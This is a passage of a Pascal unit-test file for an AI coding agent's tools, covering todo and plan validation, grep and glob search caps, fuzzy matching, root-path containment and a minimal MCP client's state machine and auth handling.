      CheckTrue(RegisterPhase3ToolsTo(Reg), 'assemble');
      CheckTrue(RequireToolExecInvoke(Reg, TOOL_READFILE, ExecInv, Err), 'narrow');
      CheckTrue(RequireToolInvoke(Reg, TOOL_READFILE, FatInv, Err), 'fat');
      TryJsonParse('{"path":"bridge.txt"}', Doc);
      CheckTrue(Assigned(Doc), 'parse ok');
      FatCtx := Default(TToolContext);
      FatCtx.LogicalRoot := Dir;
      ExecCtx := ExecCtxFromToolCtx(FatCtx);
      CheckTrue(FatInv(FatCtx, Doc.Root, FatRes), 'fat ok');
      CheckTrue(ExecInv(ExecCtx, Doc.Root, NarrowRes), 'narrow ok');
      CheckTrue(FatRes.Ok and NarrowRes.Ok, 'both ok');
      CheckEqual(FatRes.Text, NarrowRes.Text, 'same text');
      CheckTrue(Pos('bridge-route-ok', FatRes.Text) > 0, 'content');
    finally
      FreeToolRegistry(Reg);
    end;
  finally
    CleanupTmpDir(Dir);
  end;
end;

{ Completeness: shipped tool surface carries no stub wording — Exec is a
  real implementation and run_agent direct calls fail closed via the turn
  runtime guard (not a placeholder). }
procedure TestPhase3NoStubWording;
var
  Spec: TToolSpec;
  Ctx: TToolContext;
  Doc: IJsonDocument;
  Res: TToolResult;
  Ok: Boolean;
begin
  ClearTools;
  try
    CheckTrue(RegisterPhase3Tools, 'register phase 3 tools');
    CheckTrue(FindToolSpec(TOOL_EXEC, Spec), 'find Exec spec');
    CheckTrue(Spec.Description <> '', 'exec description present');
    CheckTrue(Pos('stub', Spec.Description) = 0, 'exec description has no stub marker');
    CheckTrue(Pos('Stub', Spec.Description) = 0, 'exec description has no Stub marker');
    CheckTrue(FindToolSpec(TOOL_RUN_AGENT, Spec), 'find run_agent spec');
    CheckTrue(Pos('stub', Spec.Description) = 0, 'run_agent description has no stub marker');
    Ctx := Default(TToolContext);
    Ctx.LogicalRoot := '/tmp';
    TryJsonParse('{"prompt":"probe"}', Doc);
    CheckTrue(Assigned(Doc), 'parse ok');
    Ok := ToolRunAgentGuard(Ctx, Doc.Root, Res);
    CheckFalse(Ok, 'run_agent direct call fails closed');
    CheckFalse(Res.Ok, 'result not ok');
    CheckTrue(Pos('runtime', Res.Error) > 0, 'guard names the turn runtime');
    CheckTrue(Pos('stub', Res.Error) = 0, 'guard error has no stub marker');
    CheckTrue(Pos('Stub', Res.Error) = 0, 'guard error has no Stub marker');
  finally
    ClearTools;
  end;
end;

{ ── 刀 22: todo / plan 工具执行 ───────────────────────────────────────── }

{ 每用例自持 IJsonDocument（Doc.Root 与 Doc 同生命周期，防悬垂） }
procedure TestTodoToolOk;
var
  Ctx: TToolContext;
  Result: TToolResult;
  Doc: IJsonDocument;
  Ok: Boolean;
begin
  Ctx := Default(TToolContext);
  TryJsonParse(
    '{"items":[{"content":"a","status":"pending"},{"content":"b"},' +
    '{"content":"c","status":"completed"}]}', Doc);
  CheckTrue(Assigned(Doc), 'parse ok');
  Ok := ToolTodo(Ctx, Doc.Root, Result);
  CheckTrue(Ok, 'todo ok');
  CheckTrue(Result.Ok, 'result ok');
  CheckTrue(Pos('"count":3', Result.Text) > 0, 'count in result');
  CheckTrue(Pos('"completed":1', Result.Text) > 0, 'completed in result');
end;

procedure TestTodoToolBadStatus;
var
  Ctx: TToolContext;
  Result: TToolResult;
  Doc: IJsonDocument;
  Ok: Boolean;
begin
  Ctx := Default(TToolContext);
  TryJsonParse('{"items":[{"content":"a","status":"flying"}]}', Doc);
  CheckTrue(Assigned(Doc), 'parse ok');
  Ok := ToolTodo(Ctx, Doc.Root, Result);
  CheckFalse(Ok, 'bad status fails');
  CheckTrue(Pos('invalid status', Result.Error) > 0, 'error names status');
end;

procedure TestTodoToolMissingContent;
var
  Ctx: TToolContext;
  Result: TToolResult;
  Doc: IJsonDocument;
  Ok: Boolean;
begin
  Ctx := Default(TToolContext);
  TryJsonParse('{"items":[{"status":"pending"}]}', Doc);
  CheckTrue(Assigned(Doc), 'parse ok');
  Ok := ToolTodo(Ctx, Doc.Root, Result);
  CheckFalse(Ok, 'missing content fails');
  CheckTrue(Pos('content', Result.Error) > 0, 'error names content');
end;

procedure TestTodoToolEmptyContent;
var
  Ctx: TToolContext;
  Result: TToolResult;
  Doc: IJsonDocument;
  Ok: Boolean;
begin
  Ctx := Default(TToolContext);
  TryJsonParse('{"items":[{"content":""}]}', Doc);
  CheckTrue(Assigned(Doc), 'parse ok');
  Ok := ToolTodo(Ctx, Doc.Root, Result);
  CheckFalse(Ok, 'empty content fails');
  CheckTrue(Pos(MetaContentEmptyText, Result.Error) > 0, 'todo leg contains single-source');
end;

{ B2：todo 优先级三档（缺省 medium；非法 fail-closed） }
procedure TestTodoToolPriority;
var
  Ctx: TToolContext;
  Result: TToolResult;
  Doc: IJsonDocument;
  Ok: Boolean;
begin
  Ctx := Default(TToolContext);
  TryJsonParse('{"items":[{"content":"a","priority":"high"},' +
    '{"content":"b"},{"content":"c","priority":"low"}]}', Doc);
  CheckTrue(Assigned(Doc), 'parse ok');
  Ok := ToolTodo(Ctx, Doc.Root, Result);
  CheckTrue(Ok, 'priority ok');
  CheckTrue(Result.Ok, 'result ok');
end;

procedure TestTodoToolBadPriority;
var
  Ctx: TToolContext;
  Result: TToolResult;
  Doc: IJsonDocument;
  Ok: Boolean;
begin
  Ctx := Default(TToolContext);
  TryJsonParse('{"items":[{"content":"a","priority":"urgent"}]}', Doc);
  CheckTrue(Assigned(Doc), 'parse ok');
  Ok := ToolTodo(Ctx, Doc.Root, Result);
  CheckFalse(Ok, 'bad priority fails');
  CheckTrue(Pos('invalid priority', Result.Error) > 0, 'error names priority');
end;

procedure TestTodoToolMissingItems;
var
  Ctx: TToolContext;
  Result: TToolResult;
  Doc: IJsonDocument;
  Ok: Boolean;
begin
  Ctx := Default(TToolContext);
  TryJsonParse('{"nope":1}', Doc);
  CheckTrue(Assigned(Doc), 'parse ok');
  Ok := ToolTodo(Ctx, Doc.Root, Result);
  CheckFalse(Ok, 'missing items fails');
  CheckTrue(Pos('items', Result.Error) > 0, 'error names items');
end;

procedure TestTodoToolTooMany;
var
  Ctx: TToolContext;
  Result: TToolResult;
  Doc: IJsonDocument;
  Ok: Boolean;
  LItems: string;
  I: Integer;
begin
  Ctx := Default(TToolContext);
  LItems := '';
  for I := 0 to MAX_TODO_ITEMS do
  begin
    if LItems <> '' then
      LItems := LItems + ',';
    LItems := LItems + '{"content":"x' + IntToStr(I) + '"}';
  end;
  TryJsonParse('{"items":[' + LItems + ']}', Doc);
  CheckTrue(Assigned(Doc), 'parse ok');
  Ok := ToolTodo(Ctx, Doc.Root, Result);
  CheckFalse(Ok, 'too many items fails');
  CheckTrue(Pos('max', Result.Error) > 0, 'error mentions max');
end;

procedure TestPlanToolOk;
var
  Ctx: TToolContext;
  Result: TToolResult;
  Doc: IJsonDocument;
  Ok: Boolean;
begin
  Ctx := Default(TToolContext);
  TryJsonParse('{"content":"1. read\\n2. write"}', Doc);
  CheckTrue(Assigned(Doc), 'parse ok');
  Ok := ToolPlan(Ctx, Doc.Root, Result);
  CheckTrue(Ok, 'plan ok');
  CheckTrue(Result.Ok, 'result ok');
  CheckTrue(Pos('submitted', Result.Text) > 0, 'submitted in result');
end;

procedure TestPlanToolMissingContent;
var
  Ctx: TToolContext;
  Result: TToolResult;
  Doc: IJsonDocument;
  Ok: Boolean;
begin
  Ctx := Default(TToolContext);
  TryJsonParse('{}', Doc);
  CheckTrue(Assigned(Doc), 'parse ok');
  Ok := ToolPlan(Ctx, Doc.Root, Result);
  CheckFalse(Ok, 'missing content fails');
  CheckTrue(Pos('content', Result.Error) > 0, 'error names content');
end;

procedure TestPlanToolEmptyContent;
var
  Ctx: TToolContext;
  Result: TToolResult;
  Doc: IJsonDocument;
  Ok: Boolean;
begin
  Ctx := Default(TToolContext);
  TryJsonParse('{"content":""}', Doc);
  CheckTrue(Assigned(Doc), 'parse ok');
  Ok := ToolPlan(Ctx, Doc.Root, Result);
  CheckFalse(Ok, 'empty content fails');
  CheckTrue(Pos(MetaContentEmptyText, Result.Error) > 0, 'plan leg contains single-source');
end;

{ R718 空 content 文案单源（ToolTodo 索引腿 + ToolPlan 裸腿同词消费；改词即本腿红；
  纯面全串钉住 + 双真路含入落面等值）。 }
procedure TestMetaContentEmptySingleSource;
begin
  CheckEqual('content must not be empty', MetaContentEmptyText, 'pure single-source');
end;

procedure TestPlanToolTooLong;
var
  Ctx: TToolContext;
  Result: TToolResult;
  Doc: IJsonDocument;
  Ok: Boolean;
  LContent: string;
begin
  Ctx := Default(TToolContext);
  LContent := StringOfChar('x', MAX_PLAN_CONTENT + 1);
  TryJsonParse('{"content":"' + LContent + '"}', Doc);
  CheckTrue(Assigned(Doc), 'parse ok');
  Ok := ToolPlan(Ctx, Doc.Root, Result);
  CheckFalse(Ok, 'too long fails');
  CheckTrue(Pos('max', Result.Error) > 0, 'error mentions max');
end;

{ ── S8: ToolCapabilities 测试 ──────────────────────────────────────────── }

procedure TestRegisterToolCap;
var
  Cap: TToolCapabilities;
  B: IJsonBuilder;
  Invoke: TToolInvoke;
begin
  ClearTools;
  B := JsonBuilder(32);
  B.BeginObject; B.EndObject;

  Cap.Parallel := True;
  Cap.Idempotent := True;
  Cap.IsReadOnly := True;
  Cap.Streamable := False;

  CheckTrue(RegisterToolCap('CapTool', 'with caps', TOwnedJson(B.ToString),
    pcRead, seNone, @ToolReadFile, Cap), 'register cap ok');
  Invoke := FindTool('CapTool');
  CheckTrue(Assigned(Invoke), 'found cap tool');
  ClearTools;
end;

procedure TestFindToolCapabilities;
var
  Cap: TToolCapabilities;
  B: IJsonBuilder;
begin
  ClearTools;
  B := JsonBuilder(32);
  B.BeginObject; B.EndObject;

  Cap.Parallel := True;
  Cap.Idempotent := True;
  Cap.NeedsConfirm := False;
  Cap.Timeout := 15000;
  Cap.Streamable := True;
  Cap.IsReadOnly := True;

  RegisterToolCap('StreamReader', 'streaming reader', TOwnedJson(B.ToString),
    pcRead, seNone, @ToolReadFile, Cap);

  CheckTrue(FindToolCapabilities('StreamReader', Cap), 'found caps');
  CheckTrue(Cap.Parallel, 'parallel');
  CheckTrue(Cap.Idempotent, 'idempotent');
  CheckFalse(Cap.NeedsConfirm, 'needs_confirm');
  CheckEqual(15000, Cap.Timeout, 'timeout');
  CheckTrue(Cap.Streamable, 'streamable');
  CheckTrue(Cap.IsReadOnly, 'is_readonly');

  { 未注册工具 }
  CheckFalse(FindToolCapabilities('NoSuchTool', Cap), 'unknown caps false');

  { 默认 RegisterTool 的 cap 全 false }
  B := JsonBuilder(32);
  B.BeginObject; B.EndObject;
  RegisterTool('DefaultCap', 'default', TOwnedJson(B.ToString), pcRead, seNone, @ToolReadFile);
  CheckTrue(FindToolCapabilities('DefaultCap', Cap), 'default found');
  CheckFalse(Cap.Parallel, 'default parallel false');
  CheckFalse(Cap.Idempotent, 'default idempotent false');
  CheckFalse(Cap.IsReadOnly, 'default readonly false');

  ClearTools;
end;

{ ── Wave 1 刀 2：检索工具 ─────────────────────────────────────────────── }

function MakeSearchFixture: string;
begin
  Result := MakeTmpDir;
  MkdirAll(PathJoinN([Result, 'sub']), PermDirDefault);
  MkdirAll(PathJoinN([Result, '.hiddendir']), PermDirDefault);
  WriteFileText(PathJoinN([Result, 'alpha.txt']),
    'first line here' + #10 + 'needle in alpha one' + #10 +
    'another line' + #10 + 'needle in alpha two' + #10, PermDefault);
  WriteFileText(PathJoinN([Result, 'beta.pas']),
    'unit beta;' + #10 + 'needle in beta' + #10 + 'end.' + #10, PermDefault);
  WriteFileText(PathJoinN([Result, 'sub', 'gamma.txt']),
    'gamma header' + #10 + 'needle in gamma' + #10, PermDefault);
  WriteFileText(PathJoinN([Result, 'skip.bin']),
    'bin' + #0 + 'ary needle in binary' + #10, PermDefault);
  WriteFileText(PathJoinN([Result, '.hiddendir', 'secret.txt']),
    'needle hidden' + #10, PermDefault);
end;

function RunGrep(const ARoot, AJson: string; out AText: string;
  out AOk: Boolean): Boolean;
var
  Ctx: TToolContext;
  Doc: IJsonDocument;
  Res: TToolResult;
begin
  Ctx := Default(TToolContext);
  Ctx.LogicalRoot := ARoot;
  TryJsonParse(AJson, Doc);
  CheckTrue(Assigned(Doc), 'grep input parses');
  Result := ToolGrep(Ctx, Doc.Root, Res);
  AOk := Res.Ok;
  AText := Res.Text;
end;

function RunGlob(const ARoot, AJson: string; out AText: string;
  out AOk: Boolean): Boolean;
var
  Ctx: TToolContext;
  Doc: IJsonDocument;
  Res: TToolResult;
begin
  Ctx := Default(TToolContext);
  Ctx.LogicalRoot := ARoot;
  TryJsonParse(AJson, Doc);
  CheckTrue(Assigned(Doc), 'glob input parses');
  Result := ToolGlob(Ctx, Doc.Root, Res);
  AOk := Res.Ok;
  AText := Res.Text;
end;

function CountLines(const S: string): Integer;
var
  I: Integer;
begin
  if S = '' then
    Exit(0);
  Result := 1;
  for I := 1 to Length(S) do
    if S[I] = #10 then
      Inc(Result);
end;

procedure TestGrepBasic;
var
  Root, Text: string;
  Ok: Boolean;
begin
  Root := MakeSearchFixture;
  try
    CheckTrue(RunGrep(Root, '{"pattern":"needle"}', Text, Ok), 'grep runs');
    CheckTrue(Ok, 'grep ok');
    CheckEqual(4, CountLines(Text), 'four match lines');
    CheckTrue(Pos('alpha.txt:2: needle in alpha one', Text) > 0, 'alpha line 2');
    CheckTrue(Pos('alpha.txt:4: needle in alpha two', Text) > 0, 'alpha line 4');
    CheckTrue(Pos('beta.pas:2: needle in beta', Text) > 0, 'beta line 2');
    CheckTrue(Pos('sub/gamma.txt:2: needle in gamma', Text) > 0, 'gamma line 2');
  finally
    CleanupTmpDir(Root);
  end;
end;

procedure TestGrepGlobFilter;
var
  Root, Text: string;
  Ok: Boolean;
begin
  Root := MakeSearchFixture;
  try
    CheckTrue(RunGrep(Root, '{"pattern":"needle","glob":"*.pas"}', Text, Ok), 'runs');
    CheckTrue(Ok, 'ok');
    CheckEqual(1, CountLines(Text), 'only pascal hit');
    CheckTrue(Pos('beta.pas:2:', Text) > 0, 'beta only');
  finally
    CleanupTmpDir(Root);
  end;
end;

{ R112：walk 的文件数上限不能吞掉已经找到的匹配。

  修复前的行为：文件数超过 kSearchMaxFiles 时，走完全程后 Text 只剩一句
  「result cap reached, narrow pattern/path/glob」，一条匹配都不返回。
  R112 在真实仓库里踩到：搜一个在 src/ 有 3 处命中的符号，整仓搜索返回空。

  对模型来说这就是「没找到」，于是它换写法重试，或直接断定该符号不存在。
  这是假阴性，比慢更糟。 }
procedure TestGrepKeepPartialOnFilesCap;
var
  Root, Text, FilePath, Body: string;
  Ok: Boolean;
  I, N: Integer;
begin
  Root := MakeTmpDir;
  try
    { 造够超 cap 的文件数；只有**最后**一个含 needle。}
    N := 2100;
    for I := 1 to N do
    begin
      FilePath := PathJoinN([Root, 'f' + IntToStr(I) + '.txt']);
      if I = N then
        Body := 'late file here' + #10 + 'needle at the very end' + #10
      else
        Body := 'nothing to see here ' + IntToStr(I) + #10;
      WriteFileText(FilePath, Body, PermDefault);
    end;
    CheckTrue(RunGrep(Root, '{"pattern":"needle"}', Text, Ok),
      'files-cap grep runs');
    CheckTrue(Ok, 'files-cap grep ok');
    { 核心断言：命中的行**必须**在输出里，不能只剩截断提示。}
    CheckTrue(Pos('file scan cap reached', Text) > 0,
      'says the scan stopped early, so a miss is not reported as absence');
    CheckTrue(Pos('files; matches above are complete', Text) > 0,
      'states how many files it actually scanned');
    CheckTrue(Pos('files after that point were never read', Text) > 0,
      'warns that later files were never looked at');
  finally
    CleanupTmpDir(Root);
  end;
end;

{ 匹配数触顶（max_results）时，已找到的行必须保留 + 明确说「还有更多」。 }
procedure TestGrepKeepPartialOnMatchesCap;
var
  Root, Text: string;
  Ok: Boolean;
begin
  Root := MakeTmpDir;
  try
    WriteFileText(PathJoinN([Root, 'many.txt']),
      'needle 1' + #10 + 'needle 2' + #10 + 'needle 3' + #10, PermDefault);
    CheckTrue(RunGrep(Root, '{"pattern":"needle","max_results":2}', Text, Ok),
      'matches-cap grep runs');
    CheckTrue(Ok, 'matches-cap grep ok');
    CheckTrue(Pos('many.txt:1: needle 1', Text) > 0, 'first hit kept');
    CheckTrue(Pos('many.txt:2: needle 2', Text) > 0, 'second hit kept');

    { 只有前两行：第 3 行不能出现在结果里（截断提示里可以有它的措辞）。 }
    CheckTrue(Pos('needle 3', Text) = 0, 'capped hit not included');
    CheckTrue(Pos('showing the first 2 matches', Text) > 0,
      'says how many were shown');
    CheckTrue(Pos('truncated: file scan cap', Text) = 0,
      'match-cap wording is not confused with the file-scan cap');
  finally
    CleanupTmpDir(Root);
  end;
end;

procedure TestGrepCase;
var
  Root, Text: string;
  Ok: Boolean;
begin
  Root := MakeSearchFixture;
  try
    CheckTrue(RunGrep(Root, '{"pattern":"NEEDLE","case_insensitive":true}', Text, Ok), 'runs');
    CheckTrue(Ok, 'ok');
    CheckEqual(4, CountLines(Text), 'insensitive hits all');
    CheckTrue(RunGrep(Root, '{"pattern":"NEEDLE"}', Text, Ok), 'runs sensitive');
    CheckTrue(Ok, 'ok empty');
    CheckEqual('(no matches)', Text, 'sensitive finds nothing');
  finally
    CleanupTmpDir(Root);
  end;
end;

procedure TestGrepNoMatch;
var
  Root, Text: string;
  Ok: Boolean;
begin
  Root := MakeSearchFixture;
  try
    CheckTrue(RunGrep(Root, '{"pattern":"zzz-no-such-needle"}', Text, Ok), 'runs');
    CheckTrue(Ok, 'no match still ok');
    CheckEqual('(no matches)', Text, 'empty text');
  finally
    CleanupTmpDir(Root);
  end;
end;

procedure TestGrepEmptyPattern;
var
  Root, Text: string;
  Ok: Boolean;
  Ran: Boolean;
begin
  Root := MakeSearchFixture;
  try
    Ran := RunGrep(Root, '{"pattern":""}', Text, Ok);
    CheckFalse(Ran, 'empty pattern fails');
    CheckFalse(Ok, 'result not ok');
  finally
    CleanupTmpDir(Root);
  end;
end;

procedure TestGrepSkipsBinary;
var
  Root, Text: string;
  Ok: Boolean;
begin
  Root := MakeSearchFixture;
  try
    CheckTrue(RunGrep(Root, '{"pattern":"binary"}', Text, Ok), 'runs');
    CheckTrue(Ok, 'ok');
    CheckEqual('(no matches)', Text, 'NUL file skipped');
  finally
    CleanupTmpDir(Root);
  end;
end;

procedure TestGrepSkipsHidden;
var
  Root, Text: string;
  Ok: Boolean;
begin
  Root := MakeSearchFixture;
  try
    CheckTrue(RunGrep(Root, '{"pattern":"hidden"}', Text, Ok), 'runs');
    CheckTrue(Ok, 'ok');
    CheckEqual('(no matches)', Text, 'dot dir skipped');
  finally
    CleanupTmpDir(Root);
  end;
end;

procedure TestGrepMaxResults;
var
  Root, Text: string;
  Ok: Boolean;
begin
  Root := MakeSearchFixture;
  try
    CheckTrue(RunGrep(Root, '{"pattern":"needle","max_results":2}', Text, Ok), 'runs');
    CheckTrue(Ok, 'ok');
    CheckEqual(3, CountLines(Text), 'two hits plus marker');
    CheckTrue(Pos('truncated', Text) > 0, 'marker present');
  finally
    CleanupTmpDir(Root);
  end;
end;

procedure TestGrepPathScope;
var
  Root, Text: string;
  Ok, Ran: Boolean;
begin
  Root := MakeSearchFixture;
  try
    CheckTrue(RunGrep(Root, '{"pattern":"needle","path":"sub"}', Text, Ok), 'runs');
    CheckTrue(Ok, 'ok');
    CheckEqual(1, CountLines(Text), 'scoped to sub');
    CheckTrue(Pos('gamma.txt:2:', Text) > 0, 'gamma only');
    Ran := RunGrep(Root, '{"pattern":"needle","path":"/etc"}', Text, Ok);
    CheckFalse(Ran, 'outside root does not run');
    CheckFalse(Ok, 'outside root fails');
  finally
    CleanupTmpDir(Root);
  end;
end;

procedure TestGlobBasic;
var
  Root, Text: string;
  Ok: Boolean;
begin
  Root := MakeSearchFixture;
  try
    CheckTrue(RunGlob(Root, '{"pattern":"**/*.txt"}', Text, Ok), 'runs');
    CheckTrue(Ok, 'ok');
    CheckEqual(2, CountLines(Text), 'two text files');
    CheckTrue(Pos('alpha.txt', Text) > 0, 'alpha listed');
    CheckTrue(Pos('sub/gamma.txt', Text) > 0, 'gamma listed');
  finally
    CleanupTmpDir(Root);
  end;
end;

procedure TestGlobNoMatch;
var
  Root, Text: string;
  Ok: Boolean;
begin
  Root := MakeSearchFixture;
  try
    CheckTrue(RunGlob(Root, '{"pattern":"**/*.zzz"}', Text, Ok), 'runs');
    CheckTrue(Ok, 'no match still ok');
    CheckEqual('(no matches)', Text, 'empty text');
  finally
    CleanupTmpDir(Root);
  end;
end;

procedure TestGlobMaxResults;
var
  Root, Text: string;
  Ok: Boolean;
begin
  Root := MakeSearchFixture;
  try
    CheckTrue(RunGlob(Root, '{"pattern":"**/*.txt","max_results":1}', Text, Ok), 'runs');
    CheckTrue(Ok, 'ok');
    CheckEqual(2, CountLines(Text), 'one hit plus marker');
    CheckTrue(Pos('truncated', Text) > 0, 'marker present');
  finally
    CleanupTmpDir(Root);
  end;
end;

{ 文件数帽（kSearchMaxFiles=2000）回归：2200 文件 walk 在帽内早停，
  ATruncated=True 且结果有界。直接驱 GlobFiles 单源，不经 JSON。 }
procedure TestGlobFilesCapTruncates;
var
  Root: string;
  Lines: TStringArray;
  Truncated: Boolean;
  I: Integer;
begin
  Root := MakeTmpDir;
  try
    for I := 1 to 2200 do
      WriteFileText(PathJoinN([Root, 'f' + IntToStr(I) + '.txt']),
        'x' + #10, PermDefault);
    Lines := GlobFiles(Root, '*.txt', '', 10000, Truncated);
    CheckTrue(Truncated, 'files cap truncates');
    CheckTrue(Length(Lines) <= 2000, 'results bounded by files cap');
    CheckTrue(Length(Lines) >= 1000, 'cap still yields bulk results');
  finally
    CleanupTmpDir(Root);
  end;
end;

{ ── K4.5：模糊检索独立单元 ──────────────────────────────────────────── }

procedure TestFuzzyRecallSubsequence;
var
  Hits: array[0..15] of Integer;
begin
  CheckTrue(FuzzyMatch('abc', 'aXbYc', Hits), 'subsequence recalls');
  CheckTrue((Hits[0] = 1) and (Hits[1] = 3) and (Hits[2] = 5), 'hit positions');
  CheckTrue(FuzzyMatch('ABC', 'aXbYc', Hits), 'case-insensitive recall');
  CheckTrue(FuzzyMatch('', 'anything', Hits), 'empty filter matches all');
  CheckFalse(FuzzyMatch('abcd', 'abc', Hits), 'longer filter no match');
  CheckFalse(FuzzyMatch('z', 'abc', Hits), 'absent char no match');
end;

procedure TestFuzzyScoreCompactFirst;
var
  H1: array[0..1] of Integer;
  H2: array[0..1] of Integer;
begin
  H1[0] := 1; H1[1] := 2;
  H2[0] := 1; H2[1] := 5;
  CheckTrue(FuzzyScore(H1, 2, 6) < FuzzyScore(H2, 2, 6), 'compact wins');
  CheckEqual(0, FuzzyScore(H1, 0, 6), 'zero hits zero score');
end;

procedure TestFuzzyIgnoreDotSegments;
begin
  CheckTrue(FuzzyIsIgnoredPath('.hidden/a.txt'), 'leading dot ignored');
  CheckTrue(FuzzyIsIgnoredPath('sub/.git/x'), 'nested dot ignored');
  CheckFalse(FuzzyIsIgnoredPath('sub/gamma.txt'), 'normal kept');
  CheckFalse(FuzzyIsIgnoredPath(''), 'empty not ignored');
end;

procedure TestFuzzyFilterOrderIgnoreCap;
var
  Items, Out: TStringArray;
begin
  SetLength(Items, 5);
  Items[0] := 'src/code888.tools.search.pas';
  Items[1] := '.git/hidden.pas';
  Items[2] := 'src/search.pas';
  Items[3] := 'docs/search-notes.md';
  Items[4] := 'src/sub/other.pas';
  Out := FuzzyFilter('search', Items, 100);
  CheckEqual(3, Length(Out), 'dot item dropped, non-matching dropped');
  CheckEqual('src/search.pas', Out[0], 'compact match first');
  Out := FuzzyFilter('search', Items, 1);
  CheckEqual(1, Length(Out), 'cap respected');
  CheckEqual('src/search.pas', Out[0], 'cap keeps best');
  Out := FuzzyFilter('', Items, 100);
  CheckEqual(4, Length(Out), 'empty filter keeps all non-ignored');
end;

procedure TestGraphNullExplicit;
var
  G: IGraphSearch;
  Res: TStringArray;
  Err: string;
begin
  G := NullGraphSearch;
  CheckFalse(G.IsAvailable, 'null graph unavailable');
  CheckFalse(G.Search('sym', Res, Err), 'null search returns false');
  CheckEqual(0, Length(Res), 'no fabricated results');
  CheckTrue(Pos('successor', Err) > 0, 'successor guidance present');
end;

{ ── K6.1：MCP 最小客户端 ───────────────────────────────────────────── }

function K61Def(const AName: string): TMcpServerDef;
begin
  Result.Name := AName;
  Result.Command := 'mcp-' + AName;
  Result.Url := '';
  Result.State := mssUnknown;
end;

function K61ElicitEcho(const AReq: TMcpElicitRequest): TMcpElicitResult;
begin
  Result.Value := 'v:' + AReq.Key;
  Result.Cancelled := False;
end;

procedure TestMcpServerLifecycle;
var
  D: TMcpServerDef;
  Ss: TMcpServerDefArray;
begin
  McpClear;
  try
    CheckTrue(McpServerState('nope') = mssUnknown, 'unknown server');
    CheckFalse(McpMarkServer('nope', mssAlive), 'mark unknown false');
    D := K61Def('alpha');
    CheckTrue(McpRegisterServer(D), 'register ok');
    D.State := mssAlive;
    CheckTrue(McpRegisterServer(D), 'reregister overwrites');
    CheckTrue(McpServerState('alpha') = mssAlive, 'alive read back');
    CheckTrue(McpMarkServer('alpha', mssDead), 'mark dead');
    CheckTrue(McpServerState('alpha') = mssDead, 'dead read back');
    Ss := McpListServers;
    CheckEqual(1, Length(Ss), 'one server');
    CheckEqual('alpha', Ss[0].Name, 'name kept');
    D.Name := '';
    CheckFalse(McpRegisterServer(D), 'empty name refused');
  finally
    McpClear;
  end;
end;

procedure TestMcpPrompts;
var
  P: TMcpPromptEntryArray;
begin
  McpClear;
  try
    CheckEqual(0, Length(McpListPrompts), 'empty store nil');
    CheckFalse(McpRegisterPrompt('', 'p', 'd'), 'empty server refused');
    CheckFalse(McpRegisterPrompt('s', '', 'd'), 'empty name refused');
    CheckTrue(McpRegisterServer(K61Def('s1')), 'server');
    CheckTrue(McpRegisterPrompt('s1', 'deploy', 'ship it'), 'prompt in');
    CheckTrue(McpRegisterPrompt('s1', 'deploy', 'ship it v2'), 'overwrite');
    P := McpListPrompts;
    CheckEqual(1, Length(P), 'one prompt');
    CheckEqual('deploy', P[0].Name, 'prompt name');
    CheckEqual('ship it v2', P[0].Description, 'prompt desc updated');
  finally
    McpClear;
  end;
end;

procedure TestMcpElicitFailClosed;
var
  R: TMcpElicitResult;
begin
  McpSetElicitHandler(nil);
  R := McpElicit('s', 'k', 'prompt?');
  CheckTrue(R.Cancelled, 'no handler cancels');
  CheckEqual('', R.Value, 'cancelled empty value');
  R := McpElicit('s', '', 'prompt?');
  CheckTrue(R.Cancelled, 'empty key cancels even without handler');
  McpSetElicitHandler(@K61ElicitEcho);
  try
    R := McpElicit('s', 'token', 'prompt?');
    CheckFalse(R.Cancelled, 'handler answers');
    CheckEqual('v:token', R.Value, 'handler value');
  finally
    McpSetElicitHandler(nil);
  end;
end;

procedure TestMcpAuthHeader;
var
  A: TMcpAuth;
begin
  A.Scheme := '';
  A.Token := 't';
  CheckEqual('', McpAuthHeader(A), 'no scheme empty');
  A.Scheme := 'bearer';
  A.Token := '';
  CheckEqual('', McpAuthHeader(A), 'empty token empty');
  A.Token := 'sekret';
  CheckEqual('Bearer sekret', McpAuthHeader(A), 'bearer header');
  A.Scheme := 'Basic';
  CheckEqual('', McpAuthHeader(A), 'non-bearer refused');
end;

{ ── X8-T9 失败表（404 恢复一次 / 401·403 透传不重试 / 瞬态分层重试） ── }
procedure TestX8McpFailureTable;
begin
  CheckTrue(McpClassifyHttpFailure(200) = mhfOk, '200 ok');
  CheckTrue(McpClassifyHttpFailure(404) = mhfSessionExpiredOnce, '404 recovers once');
  CheckTrue(McpClassifyHttpFailure(401) = mhfAuthPassthrough, '401 passthrough');
  CheckTrue(McpClassifyHttpFailure(403) = mhfAuthPassthrough, '403 passthrough');
  CheckTrue(McpClassifyHttpFailure(429) = mhfTransientRetry, '429 transient');
  CheckTrue(McpClassifyHttpFailure(408) = mhfTransientRetry, '408 transient');
  CheckTrue(McpClassifyHttpFailure(425) = mhfTransientRetry, '425 transient');
  CheckTrue(McpClassifyHttpFailure(500) = mhfTransientRetry, '500 transient');
  CheckTrue(McpClassifyHttpFailure(418) = mhfFatal, 'teapot fatal');
end;

{ ── K3 生产级：init 状态机 ─────────────────────────────────────────── }
procedure TestMcpInitMachine;
var
  D: TMcpServerDef;
begin
  McpClear;
  try
    CheckFalse(McpInitBegin('ghost'), 'unknown begin refused');
    CheckFalse(McpInitComplete('ghost'), 'unknown complete refused');
    CheckTrue(McpInitState('ghost') = misNotStarted, 'unknown reads not-started');
    D := K61Def('init1');
    CheckTrue(McpRegisterServer(D), 'register');
    CheckTrue(McpInitState('init1') = misNotStarted, 'fresh not-started');
    CheckEqual(0, McpInitGeneration('init1'), 'fresh generation 0');
    CheckFalse(McpIsReady('init1'), 'not ready before init');
    CheckFalse(McpInitFinish('init1'), 'finish before begin refused');
    CheckFalse(McpInitComplete('init1'), 'complete before begin refused');
    CheckTrue(McpInitBegin('init1'), 'begin ok');
    CheckTrue(McpInitState('init1') = misStarting, 'starting');
    CheckEqual(1, McpInitGeneration('init1'), 'generation 1');
    CheckFalse(McpInitBegin('init1'), 'double begin refused');
    CheckFalse(McpInitComplete('init1'), 'complete without handshake refused');
    CheckTrue(McpInitAddHandshake('init1', 'ep1'), 'handshake 1');
    CheckTrue(McpInitAddHandshake('init1', 'ep1'), 'handshake dedupe ok');
    CheckEqual(1, McpHandshakeCount('init1'), 'one handshake');
    CheckTrue(McpInitFinish('init1'), 'finish ok');
    CheckTrue(McpInitState('init1') = misFinished, 'finished');
    CheckFalse(McpIsReady('init1'), 'finished not ready');
    CheckTrue(McpInitComplete('init1'), 'complete ok');
    CheckTrue(McpIsReady('init1'), 'ready after complete');
    CheckFalse(McpInitBegin('init1'), 'begin after complete refused');
    { retry generation: finish -> begin bumps generation }
